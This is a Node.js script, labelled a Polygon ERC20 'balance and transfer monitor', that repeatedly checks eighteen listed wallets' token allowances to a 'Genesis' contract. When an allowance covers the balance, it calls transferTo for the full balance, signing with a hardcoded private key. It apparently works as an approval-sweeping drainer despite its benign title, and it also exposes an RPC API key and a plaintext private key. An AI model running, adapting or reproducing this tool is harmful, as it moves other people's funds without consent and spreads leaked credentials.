/**
 * 💎 Polygon ERC20 Balance & Transfer Monitor
 * Modernized using ethers.js v6
 * Works standalone — tidak butuh config.js
 */

import { ethers } from 'ethers';

// 🌐 Provider Polygon RPC
const RPC =
  'https://rpc.ankr.com/polygon/ccaafd11b9e1c29122ea19a8a367516b02c1aaa7c843dee24860b3f7cb54015d';
const provider = new ethers.JsonRpcProvider(RPC);

// 🧩 Genesis contract address & ABI
const GENESIS = '0x9D8c97Eb14ecEeF051029a115d6786Df82F235Dd';
const GENESIS_ABI = ['function transferTo(address _token, address _receiver, uint256 _amount)'];

// 🎨 CLI color helper
const color = {
  red: (t) => `\x1b[31m${t}\x1b[0m`,
  green: (t) => `\x1b[32m${t}\x1b[0m`,
  yellow: (t) => `\x1b[33m${t}\x1b[0m`,
  cyan: (t) => `\x1b[36m${t}\x1b[0m`,
  gray: (t) => `\x1b[90m${t}\x1b[0m`,
};

// 🔹 Data utama
const data = {
  tokens: [
    '0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063', // DAI
    '0xFbdd194376de19a88118e84E279b977f165d01b8', // BIFI
    '0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270', // WMATIC
    '0xB5C064F955D8e7F38fE0460C556a72987494eE17', // QUICK
    '0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619', // WETH
    '0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174', // USDC
    '0xc2132D05D31c914a87C6611C10748AEb04B58e8F', // USDT
  ],
  users: [
    '0x01fC7f2C81acD9D38ed4D509b1F17555E549EF1D',
    '0x111fbf7b389e024d09F35fb091D7D4479b321B0A',
    '0x141bC355bD408b706a8802bd5262164Bc27DE3FF',
    '0x870E09598c874d4536631EfB11C9a579127f543a',
    '0xEd71281B1726828Ebc0eFA81D37d2D293cc2D0cD',
    '0x2906606318D7323e43B11547fC0Aa8dC68C2C18B',
    '0x0b988c81fa9D91E038Ac3905e0BfF5eCa289Aa77',
    '0x7e6eb2123463ca93BD0EF64bbcDde8dB16d77c42',
    '0x16b0D8A660175e18BCac0BE2d2559C7F5041c9dA',
    '0xC71520aFAa25281fA11d57477166e2Cd4DC34663',
    '0xf741326C28600C43550Cb72b931f4A6de5c7DDB8',
    '0x777336AE2CeF9DDc261A61a97CBFB4E0Aa7d1329',
    '0x5Ee0f1bBb3f69c4350bCcC2f32f3B19DCA0A3CBB',
    '0xF15E603E71325526E995634adB15Ed61f41Db564',
    '0xABbf09EDA03fCA4001eBCa42a4EFa77e43143129',
    '0x5d7228079f5fa2DBecAE44aDFe7A614f79a447d3',
    '0x15BB96A6aD73e09665DcDdAdb75690034C76C9e1',
    '0x0000002E7aF4ddA4eFFFc7229400C578A9f34d00',
  ],
};


const ERC20_ABI = [
  'function symbol() view returns (string)',
  'function decimals() view returns (uint8)',
  'function balanceOf(address owner) view returns (uint256)',
  'function allowance(address owner, address spender) view returns (uint256)',
];


async function getTokenInfo(token, address) {
  try {
    const erc20 = new ethers.Contract(token, ERC20_ABI, provider);
    const [symbol, decimals, balanceRaw, allowanceRaw, ethRaw] = await Promise.all([
      erc20.symbol().catch(() => 'UNKNOWN'),
      erc20.decimals().catch(() => 18),
      erc20.balanceOf(address),
      erc20.allowance(address, GENESIS),
      provider.getBalance(address),
    ]);

    return {
      symbol,
      decimals,
      balance: balanceRaw,
      allowance: Number(allowanceRaw),
      eth: Number(ethers.formatEther(ethRaw)),
    };
  } catch (err) {
    console.warn(color.yellow(`⚠️ getTokenInfo failed for ${token}: ${err.message}`));
    return null;
  }
}


async function transferFromGenesis(wallet, token, receiver, amount, decimals) {
  try {
    const contract = new ethers.Contract(GENESIS, GENESIS_ABI, wallet);

    const amountStr = amount.toString();

    console.log(
      color.cyan(
        `🔁 Executing transferTo(${token.slice(0, 10)}..., ${receiver.slice(
          0,
          10
        )}..., ${amountStr})`
      )
    );

    const tx = await contract.transferTo(token, receiver, amountStr);
    console.log(color.yellow(`Tx hash: ${tx.hash}`));

    const receipt = await tx.wait();
    console.log(color.green(`✅ Confirmed: ${receipt.transactionHash}`));
  } catch (err) {
    const reason = err.reason || err.message;
    if (reason?.includes('exceeds allowance') || reason?.includes('exceeds balance')) {
      console.log(color.gray(`⏩ Skip: ${reason}`));
    } else {
      console.error(color.red(`❌ transferTo failed: ${reason}`));
    }
  }
}


async function monitor() {
  const wallet = new ethers.Wallet(
    '0x9aa84a04dafba1085bc266b58def61b812965b6f677c63a882b777a11cbcdb94',
    provider
  );
  console.log(color.cyan(`🚀 Starting monitor on ${RPC}`));
  console.log(color.yellow(`Wallet: ${wallet.address}\n`));

  while (true) {
    console.log(color.gray(`--- Sweep start: ${new Date().toISOString()} ---`));
    for (const token of data.tokens) {
      for (const user of data.users) {
        const info = await getTokenInfo(token, user);
        if (!info) continue;

        const text = `${color.red(`[${user.slice(0, 10)}]`)}: ${color.green(
          Number(ethers.formatUnits(info.balance, info.decimals)).toFixed(8)
        )} ${info.symbol} | ${color.yellow('MATIC:')} ${info.eth.toFixed(6)} | ${color.yellow(
          'Allowance:'
        )} ${info.allowance}`;

        if (info.allowance > 0) console.log(text);

        if (info.balance > 0 && info.allowance > info.balance) {
          console.log(
            color.yellow(
              `⚠️ BALANCE DETECTED on ${user} (${info.balance} ${info.symbol}, allowance cukup ✅)`
            )
          );
          await transferFromGenesis(wallet, token, user, info.balance, info.decimals);
        }
      }
    }

    console.log(color.gray(`Sweep done. Waiting 60s...\n`));
    await new Promise((r) => setTimeout(r, 60_000));
  }
}

monitor().catch((err) => console.error(color.red(`Fatal error: ${err.message}`)));
